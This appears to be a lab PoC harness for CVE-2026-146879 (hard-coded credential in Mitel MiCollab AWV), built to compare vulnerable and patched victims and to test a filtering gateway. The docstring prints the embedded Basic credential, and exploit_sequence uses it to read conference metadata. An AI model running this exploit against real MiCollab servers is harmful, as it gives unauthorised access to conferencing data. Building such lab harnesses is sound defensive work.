#!/usr/bin/env python3
r"""PoC harness for CVE-2026-146879 - Mitel MiCollab AWV's hard-coded service-account credential.

What the exploit *is*, and how this harness knows
------------------------------------------------
MISA-2026-0015 (fixed in MiCollab 10.3 HF1 / 10.3.0.105, CISA KEV added 2026-12-18) describes the
attack as an unauthenticated remote attacker using the embedded AWV service-account credentials to
create and schedule conferences, gaining unauthorised use of conferencing resources and access to
conference metadata. Mitel publishes no PoC and no request sample - the vendor advisory, NVD and the
aggregate mirrors all repeat the same sentence - so the request set here is *declared* by the lane
(see the store entry's banner for the derivation) and taken from the entry the same way
`lab/pingam-133146/poc.py` takes its paths from its entry:

    GET /mca/Conferences      Authorization: Basic bWl0ZWw6bWl0ZWw=     the effect (metadata read)
    GET /mca/Conferences      Authorization: <per-deployment credential>  the control's answer
    GET /mca/Join, /mca/Welcome                                            the public pages
    GET /mca, /mca/Conferences.json, /mcdir/, /portal/, ...                the entry's negatives

`store_rows()` reads them out of `app/routes.json`, which `build-vhost.py` generates from
`gen_store_entry.py`, which is the same table the store entry renders from - so a path added to the
entry is probed in the next run and `bin/exploit-upstream.py` cannot find a claimed path that was
never measured (`lab/apim-139934`'s harness records why that matters).

The two victims come from one Containerfile (`provision.sh`); the only difference is
`credentials.embedded_accepted`, which is exactly what the fix changes.

What this script proves, and how
--------------------------------
`check` probes every declared request against one victim and prints one row per request: method,
target, status, byte count, body sha256 and an **answer class**. The class is what makes the evidence
readable, because "200" alone does not say who answered or what it cost:

    awv-account(<account>)      200 with the AWV account label the server answered for -
                                `embedded-service-account` on the vulnerable arm is the
                                **vulnerability's answer**; `per-deployment` is the control's answer
    awv-auth-failure            401 `{"error":"Authorization failed"}` - the *fix's* answer, and the
                                answer to every credential the arm does not accept
    awv-page(<name>)            200 on a public page (`Join`, `Welcome`): what an unauthenticated
                                invitee legitimately gets, so it never counts as the exploit
    http-404                    the origin's 404 document - the correct answer to the negatives
    app-redirect                the 302 to `/mca/` the victim answers at `/`
    gateway-inline(<v>)         the fleet-filter gateway answered from a deception profile, so the
                                victim never saw the request: the *other* half of the proof, never
                                counted as the exploit working
    other(<status>)             anything else

`exploit` prints that matrix and then the three-request sequence the CVE describes - the public page
(the app is alive and serves an unauthenticated caller), the metadata read with the embedded
credential (the act), the same read with the *wrong* credential (proving the endpoint does
authenticate, so step two was not an open endpoint) - and prints the verdict. The exact string is a
contract: `bin/exploit-regress.py` and `lab/exploits/CVE-2026-146879/manifest.json` read it back out
of the recorded session, so it is not a log line (skill step 6).

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8170 --arm vuln    [--out FILE] [--json FILE]
    ./poc.py exploit --target http://10.20.0.226:8170 --arm vuln    [--out FILE] [--json FILE]
    ./poc.py exploit --target http://10.20.0.226:8171 --arm patched [--out FILE]
    ./poc.py both    --vuln http://10.20.0.226:8170 --patched http://10.20.0.226:8171 \
                     --out probes/exploit-both.txt --json probes/measured.json
    ./poc.py check   --target http://127.0.0.1:8806 --arm with --host-header 10.20.0.226:8170

`--host-header` is what lets the same probe set run through the shared listener: the entry's paths are
vhost-relative, so pointing at the proxy needs the origin's authority in `Host` (the `lab/apim-139934`
and `lab/php-151113` harnesses do the same).

`both` is the mode that produces `probes/measured.json`: the store entry's `verify:` text quotes the
number of probes and both arms' verdicts, so the file has to be produced by a run that covered both
arms, and `gen_store_entry.py --check-sync` then refuses a store entry describing a different
measurement than the one on disk.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry as gse                                # noqa: E402  the entry and its routes

CVE = gse.CVE
MEASURED = os.path.join(HERE, "probes", "measured.json")

# What the app answers with, and how `classify()` tells "the vulnerability answered" from "the fix
# answered" from "a public page answered". The account label is in the body because the arm spec
# renders it there (`@@ACCOUNT@@`), which is what makes the two arms distinguishable from a response.
AWV_BODY = re.compile(rb'"application"\s*:\s*"MiCollab AWV"')
ACCOUNT = re.compile(rb'"account"\s*:\s*"([^"]*)"')
AUTH_FAILED = re.compile(rb'"error"\s*:\s*"Authorization failed"')
PAGE_TITLE = re.compile(rb"<title>MiCollab AWV - ([^<]*)</title>")


# ------------------------------------------------------------------ the request set, from the entry
def store_rows():
    """[(method, request, headers, variant, group)] - every request the entry declares, plus the app's.

    `app/routes.json` is the artefact `build-vhost.py` generates from the generator and the same one
    the container serves, so the harness, the victim and the entry read one list (the
    `lab/iis-145705` correction: the store declared one tree and the running vhost served another). It
    also carries the `app_surface` row - the `/` redirect - which the A/B needs as a request the rule
    must leave proxied. Headers come from the row rather than being rebuilt here, because the header
    *value* is half of what the entry declares (`lab/pingam-133146/poc.py`'s field-name lesson: reading
    the wrong field silently sent empty bodies and every POST answered 400).
    """
    routes = os.path.join(HERE, "app", "routes.json")
    if os.path.isfile(routes):
        with open(routes, encoding="utf-8") as handle:
            document = json.load(handle)
        if document.get("cve") != CVE:
            raise SystemExit("%s: routes.json is for %s, not %s - run build-vhost.py"
                             % (__file__, document.get("cve"), CVE))
        return [(row["method"], row["request"], dict(row.get("headers") or {}), row["variant"],
                 row["group"]) for row in document["routes"]]
    return [(method, request, dict(headers or {}), variant, group)
            for variant, group, method, request, headers in gse.variant_requests()]


# ------------------------------------------------------------------------- one request, no surprises
def probe(target, path, method="GET", headers=None, host_header=None, source_address=None):
    """One HTTP request, no redirect following, and everything the evidence needs back as a dict.

    `http.client` and not `curl`: curl follows redirects - and this app's `/` answers 302, so a
    curl-based probe would record `/mca/`'s bytes for `/` and never show the redirect the arm spec
    records (the `lab/apps/apache.md` lesson about normalised request targets).

    `source_address` is what `gw-ab.py` passes to give each probe its own client address. The gateway
    quarantines per *source* (`on_quarantined = "inline"`, `map_memo_ttl = 300`), so every probe from
    one address after the first is answered from the memo instead of by the rule under test - and
    `lab/apps/apache.md` records exactly that failure mode (a benign control from the same address as
    the exploit returns the quarantine profile and looks like a false positive).
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    conn = (http.client.HTTPSConnection(authority, timeout=20, source_address=source_address)
            if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20, source_address=source_address))
    request_headers = {"User-Agent": "ff-lab-poc/1.0 (%s)" % CVE, "Accept": "application/json"}
    request_headers.update(headers or {})
    if host_header:
        request_headers["Host"] = host_header
    conn.request(method, path, headers=request_headers)
    response = conn.getresponse()
    data = response.read()
    response_headers = dict(response.getheaders())
    conn.close()
    return {"method": method, "request": path,
            "headers": dict(headers or {}),
            "status": response.status, "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
            "response_headers": response_headers,
            "body_text": data.decode("utf-8", "replace")}


def classify(result):
    """The answer class - who answered, and with what. See the module docstring."""
    headers, body, status = result["response_headers"], result["body_text"].encode("utf-8"), \
        result["status"]
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        # The header the gateway's own answers carry (`X-Fleet-Filter-Deception:
        # exploit-probe;drip_ms=...;chunks=...`); a request the gateway *proxied* carries neither,
        # which is what makes the two arms of the A/B distinguishable from a response alone.
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    if status == 302 and lowered.get("location") == "/mca/":
        return "app-redirect"
    if status == 200 and AWV_BODY.search(body):
        account = ACCOUNT.search(body)
        return "awv-account(%s)" % (account.group(1).decode("utf-8", "replace")
                                    if account else "?")
    if status == 401 and AUTH_FAILED.search(body):
        return "awv-auth-failure"
    if status == 200 and b"<title>MiCollab AWV" in body:
        title = PAGE_TITLE.search(body)
        return "awv-page(%s)" % (title.group(1).decode("utf-8", "replace") if title else "?")
    if status == 404:
        return "http-404"
    return "other(%d)" % status


def row_text(result):
    """One matrix line: `METHOD path  status bytes sha256  class` (the CVE-2026-87887 format)."""
    target = result["request"]
    if len(target) > 62:
        target = target[:40] + ".." + target[-20:]
    return "%-6s %-62s %3d %7dB  %s  %s" % (result["method"], target, result["status"],
                                            result["bytes"], result["sha256"][:16],
                                            classify(result))


# ---------------------------------------------------------------------- the exploit sequence itself
EXPLOIT_BASELINE = "/mca/Welcome"                 # public: the app answers an unauthenticated caller
EXPLOIT_TARGET = gse.CANONICAL_PATH               # the metadata read the credential unlocks
EXPLOIT_CONTROL_AUTH = gse.basic(gse.DEPLOYMENT_USER, gse.DEPLOYMENT_PASSWORD)


def exploit_sequence(target, arm, host_header=None):
    """The three requests the CVE's abuse is, in order, with the answer each produced.

    1. `GET /mca/Welcome` with no credential - the public page an invitee uses, which proves the
       origin is alive and answering before any claim about a credential is made;
    2. `GET /mca/Conferences` with the **embedded** credential - the act itself: this is the request
       an attacker cannot normally make because they have no credential, and the body is the conference
       metadata the advisory says the credential unlocks;
    3. `GET /mca/Conferences` with the *deployment's* credential - the control inside the sequence:
       if the endpoint answered 200 for every credential then the run would prove an open endpoint
       rather than a hard-coded credential, and `lab/exploits/CVE-2026-87887` is the correction for a
       victim that answered everything the same way.

    Step 3 is also what makes the patched arm's verdict meaningful: on the fixed arm steps 1 and 3
    still answer 200 and only step 2 flips to 401, so "the fix stopped this request" and "the app is
    still the same app" are both in the same transcript.
    """
    steps = [("public-page", probe(target, EXPLOIT_BASELINE, "GET", None, host_header))]
    exploited = probe(target, EXPLOIT_TARGET, "GET",
                      {"Authorization": gse.basic(gse.EMBEDDED_USER, gse.EMBEDDED_PASSWORD)},
                      host_header)
    steps.append(("read-metadata-embedded", exploited))
    steps.append(("read-metadata-deployment",
                  probe(target, EXPLOIT_TARGET, "GET", {"Authorization": EXPLOIT_CONTROL_AUTH},
                        host_header)))
    return steps


def exploit_verdict(arm, steps):
    """EXPLOITED / NOT-VULNERABLE / CONTROL-ANSWERED / INCONCLUSIVE, plus the sentence saying why.

    `steps` is the `[(label, probe_result), ...]` list from `exploit_sequence()`.

    `--arm` is not trusted to decide the verdict: the answer decides it and the arm only names the
    file. A run against a victim that is not the arm it claims shows up here as a verdict that does not
    match the file name, which is the point (the rule `lab/php-151113`'s harness documents: the printed
    string is a contract, not a log line).
    """
    baseline, exploited, control = steps[0][1], steps[1][1], steps[2][1]
    kind = classify(exploited)
    if kind.startswith("gateway-inline"):
        return "CONTROL-ANSWERED", ("the gateway answered the metadata request from a deception "
                                    "profile (%s), so the victim never saw it - the exploit cannot be "
                                    "claimed from this run, and this is the half that proves the "
                                    "control stops it" % kind)
    if kind.startswith("awv-account"):
        account = kind[len("awv-account("):-1]
        control_kind = classify(control)
        if account == "embedded-service-account":
            return "EXPLOITED", ("the conference metadata came back for the embedded credential "
                                 "(%d bytes, sha256 %s) while the same path with this deployment's own "
                                 "credential answered %s: an unauthenticated caller read conferencing "
                                 "data it was never issued, which is the effect MISA-2026-0015 "
                                 "describes" % (exploited["bytes"], exploited["sha256"][:16],
                                                control_kind))
        return ("INCONCLUSIVE", "the endpoint answered 200 for the embedded credential but identified "
                                "the account as %r, so the arm is not the one this target was supposed "
                                "to be" % account)
    if kind == "awv-auth-failure":
        return "NOT-VULNERABLE", ("the endpoint refused the embedded credential with 401 "
                                  "`{\"error\":\"Authorization failed\"}` (sha256 %s) while the public "
                                  "page still answered %d and the deployment's own credential still "
                                  "answered %s: the hard-coded value no longer authenticates, which is "
                                  "the fixed behaviour" % (exploited["sha256"][:16], baseline["status"],
                                                           classify(control)))
    return "INCONCLUSIVE", ("the metadata request answered %s, which is neither an AWV account answer, "
                            "an authentication refusal, nor a gateway answer" % kind)


# ------------------------------------------------------------------------------------- the modes
def run_matrix(target, arm, host_header=None):
    rows = []
    for method, request, headers, variant, group in store_rows():
        result = probe(target, request, method, headers, host_header)
        result["variant"], result["group"] = variant, group
        result["arm"] = arm
        rows.append(result)
    return rows


def matrix_text(rows, target, arm, mode, extra_headers=()):
    """The transcript: one line per declared request, grouped by fixture class, plus the counts."""
    lines = ["%s %s against %s (arm: %s)%s" % (
        CVE, mode.upper(), target, arm,
        " [%s]" % "; ".join(extra_headers) if extra_headers else ""), ""]
    for group in ("positive", "negative", "app"):
        group_rows = [r for r in rows if r["group"] == group]
        if not group_rows:
            continue
        lines.append({"positive": "positive fixtures (the entry claims these)",
                      "negative": "negative fixtures (the entry must NOT claim these)",
                      "app": "the victim's own surface (the A/B's benign control)"}[group])
        lines.extend("  %s [%s]" % (row_text(r), r["variant"]) for r in group_rows)
        lines.append("")
    counts = {}
    for row in rows:
        counts[classify(row)] = counts.get(classify(row), 0) + 1
    lines.append("answer classes: " + ", ".join("%s=%d" % kv for kv in sorted(counts.items())))
    return lines


def main(argv=None):
    """CLI: the matrix, the exploit sequence and a verdict, and the merged probe log."""
    parser = argparse.ArgumentParser(description="%s PoC harness" % CVE)
    parser.add_argument("mode", choices=("check", "exploit", "both"),
                        help="check = the matrix; exploit = the matrix plus the sequence and a verdict; "
                             "both = run the vuln and patched targets and write the merged probe log")
    parser.add_argument("--target", help="http://host:port of the victim (or a listener)")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without",
                                                           "control"),
                        help="which victim/arm this run is against; names the output and the verdict")
    parser.add_argument("--host-header", default=None, help="Host header when the target is a proxy")
    parser.add_argument("--vuln", help="(`both`) the vulnerable victim's URL")
    parser.add_argument("--patched", help="(`both`) the fixed victim's URL")
    parser.add_argument("--out", default=None, help="write the transcript here")
    parser.add_argument("--json", dest="json_out", default=MEASURED,
                        help="write the machine-readable probe log here (default probes/measured.json)")
    args = parser.parse_args(argv)

    started = datetime.datetime.now(datetime.timezone.utc).isoformat(timespec="seconds")

    if args.mode == "both":
        if not (args.vuln and args.patched):
            parser.error("`both` needs --vuln and --patched")
        targets = (("vuln", args.vuln), ("patched", args.patched))
    else:
        if not args.target:
            parser.error("`%s` needs --target" % args.mode)
        targets = ((args.arm, args.target),)

    all_rows, summaries, transcripts = [], {}, []
    for arm, target in targets:
        rows = run_matrix(target, arm, args.host_header)
        all_rows.extend(rows)
        steps = exploit_sequence(target, arm, args.host_header)
        verdict, why = exploit_verdict(arm, steps)
        extra = ["Host: %s" % args.host_header] if args.host_header else []
        lines = matrix_text(rows, target, arm, args.mode if args.mode != "both" else "exploit", extra)
        if args.mode in ("exploit", "both"):
            lines.append("exploit sequence (the three requests the credential unlocks)")
            for label, step in steps:
                lines.append("  %-22s %s" % (label + ":", row_text(step)))
            lines.append("")
            lines.append("verdict: %s (%s)" % (verdict, why))
        summaries[arm] = "%s - %s" % (verdict, why)
        transcripts.append("\n".join(lines))

    text = ("\n\n".join(transcripts) if args.mode == "both" else transcripts[0])
    print(text)
    if args.out:
        os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
        with open(args.out, "w", encoding="utf-8") as handle:
            handle.write(text + "\n")
    if args.json_out:
        document = {"cve": CVE, "app": os.path.basename(HERE), "started": started,
                    "targets": {arm: target for arm, target in targets},
                    "verdicts": summaries,
                    "summary": {arm: summaries[arm] for arm, _t in targets},
                    "probes": [dict((k, v) for k, v in row.items() if k != "body_text")
                               | {"body_preview": row["body_text"][:400]} for row in all_rows]}
        os.makedirs(os.path.dirname(args.json_out) or ".", exist_ok=True)
        with open(args.json_out, "w", encoding="utf-8") as handle:
            json.dump(document, handle, indent=1, sort_keys=True)
            handle.write("\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
